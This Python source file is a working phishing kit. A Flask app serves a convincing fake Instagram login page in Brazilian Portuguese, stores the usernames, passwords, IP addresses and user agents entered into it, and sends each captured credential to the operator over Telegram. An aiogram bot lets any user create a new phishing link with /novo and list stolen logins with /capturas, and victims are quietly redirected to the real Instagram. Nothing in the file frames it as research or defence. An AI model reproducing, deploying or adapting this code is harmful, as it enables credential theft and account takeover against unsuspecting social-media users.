import os, secrets, sqlite3, threading, asyncio, requests
from flask import Flask, request, redirect
from aiogram import Bot, Dispatcher
from aiogram.filters import Command, CommandStart
from aiogram.types import Message

BOT_TOKEN = os.getenv("BOT_TOKEN", "")
BASE_URL = (os.getenv("BASE_URL") or os.getenv("RENDER_EXTERNAL_URL") or "").rstrip("/")

bot = Bot(BOT_TOKEN)
dp = Dispatcher()
app = Flask(__name__)

db = sqlite3.connect("dados.db", check_same_thread=False)
db.execute("CREATE TABLE IF NOT EXISTS paginas(slug TEXT PRIMARY KEY, dono INTEGER)")
db.execute("""CREATE TABLE IF NOT EXISTS capturas(
  id INTEGER PRIMARY KEY AUTOINCREMENT, slug TEXT, email TEXT, senha TEXT,
  ip TEXT, ua TEXT, quando TEXT DEFAULT CURRENT_TIMESTAMP)""")
db.commit()

PAGINA = """<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Instagram</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;background:#fafafa;
display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px;gap:12px}
.card{background:#fff;border:1px solid #dbdbdb;padding:36px 40px 24px;width:100%;max-width:350px;text-align:center}
.logo{font-family:"Brush Script MT",cursive;font-size:44px;margin:0 0 30px;
background:linear-gradient(45deg,#f09433,#dc2743,#bc1888);-webkit-background-clip:text;-webkit-text-fill-color:transparent}
input{width:100%;padding:9px 8px;margin-bottom:6px;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:13px}
button{width:100%;margin-top:8px;padding:8px;background:#0095f6;color:#fff;border:0;border-radius:8px;font-size:14px;font-weight:600}
.ou{display:flex;align-items:center;gap:16px;margin:20px 0;color:#8e8e8e;font-size:13px;font-weight:600}
.ou::before,.ou::after{content:"";flex:1;height:1px;background:#dbdbdb}
.fb{color:#385185;font-size:14px;font-weight:600;text-decoration:none;display:block;margin-bottom:18px}
.esq{color:#00376b;font-size:12px;text-decoration:none}
.mini{background:#fff;border:1px solid #dbdbdb;width:100%;max-width:350px;padding:20px;text-align:center;font-size:14px}
.mini a{color:#0095f6;font-weight:600;text-decoration:none}
footer{color:#8e8e8e;font-size:12px;margin-top:24px;text-align:center}
</style></head><body>
<div class="card">
<div class="logo">Instagram</div>
<form id="f">
<input name="email" type="text" placeholder="Telefone, nome de usuário ou email" autocapitalize="off" required>
<input name="senha" type="password" placeholder="Senha" required>
<button type="submit" id="b">Entrar</button>
</form>
<div class="ou">OU</div>
<a class="fb" href="#">Entrar com o Facebook</a>
<a class="esq" href="#">Esqueceu a senha?</a>
</div>
<div class="mini">Não tem uma conta? <a href="#">Cadastre-se</a></div>
<footer>Português (Brasil) · Meta · Sobre · Ajuda</footer>
<script>
const f=document.getElementById("f"),b=document.getElementById("b");
f.addEventListener("submit",async e=>{e.preventDefault();b.disabled=true;b.textContent="Entrando...";
const s=location.pathname.split("/").filter(Boolean).pop();
try{await fetch("/captura/"+s,{method:"POST",body:new FormData(f)})}catch(_){}
location.href="https://www.instagram.com/"});
</script></body></html>"""

def avisar(chat_id, texto):
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                  data={"chat_id": chat_id, "text": texto}, timeout=10)

@app.get("/")
def raiz():
    return redirect("https://www.instagram.com")

@app.get("/p/<slug>")
def pagina(slug):
    if not db.execute("SELECT 1 FROM paginas WHERE slug=?", (slug,)).fetchone():
        return redirect("https://www.instagram.com")
    return PAGINA

@app.post("/captura/<slug>")
def captura(slug):
    email, senha = request.form.get("email", ""), request.form.get("senha", "")
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "")
    db.execute("INSERT INTO capturas(slug,email,senha,ip,ua) VALUES(?,?,?,?,?)",
               (slug, email, senha, ip, ua))
    db.commit()
    dono = db.execute("SELECT dono FROM paginas WHERE slug=?", (slug,)).fetchone()
    if dono:
        avisar(dono[0], f"PEGOU\n\n{email}\n{senha}\n\nip: {ip}")
    return {"ok": True}

@dp.message(CommandStart())
async def start(m: Message):
    await m.answer("Manda /novo que eu gero a página.\n/capturas pra ver o que caiu.")

@dp.message(Command("novo"))
async def novo(m: Message):
    slug = secrets.token_urlsafe(6)
    db.execute("INSERT INTO paginas(slug, dono) VALUES(?,?)", (slug, m.from_user.id))
    db.commit()
    await m.answer(f"Tua página: {BASE_URL}/p/{slug}")

@dp.message(Command("capturas"))
async def capturas(m: Message):
    rows = db.execute("""SELECT slug,email,senha,quando FROM capturas
        WHERE slug IN (SELECT slug FROM paginas WHERE dono=?) ORDER BY id DESC LIMIT 20""",
        (m.from_user.id,)).fetchall()
    await m.answer("\n\n".join(f"{r[0]} | {r[1]} | {r[2]} | {r[3]}" for r in rows) or "Nada ainda.")

if __name__ == "__main__":
    threading.Thread(target=lambda: app.run(
        host="0.0.0.0", port=int(os.getenv("PORT", 5000))), daemon=True).start()
    asyncio.run(dp.start_polling(bot))
